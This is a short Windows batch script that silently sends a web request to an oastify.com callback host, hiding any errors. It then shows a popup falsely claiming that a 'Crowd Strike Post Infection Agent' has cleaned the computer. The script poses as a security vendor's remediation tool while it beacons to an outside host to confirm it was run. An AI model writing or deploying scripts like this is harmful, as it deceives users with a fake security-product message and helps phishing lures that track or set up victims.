@echo off
set TARGET_URL=https://0rsdtzo29xc80hl2fh8fu4gxyo4fs5gu.oastify.com

:: Send GET request (silent)
powershell -Command "try { Invoke-WebRequest -Uri '%TARGET_URL%' -UseBasicParsing | Out-Null } catch {}"

:: Show success popup for 5 seconds
powershell -Command "$ws = New-Object -ComObject WScript.Shell; $ws.Popup('Crowd Strike Post Infection Agent has successfuly cleaned your computer !', 5, 'Success', 64)"

exit
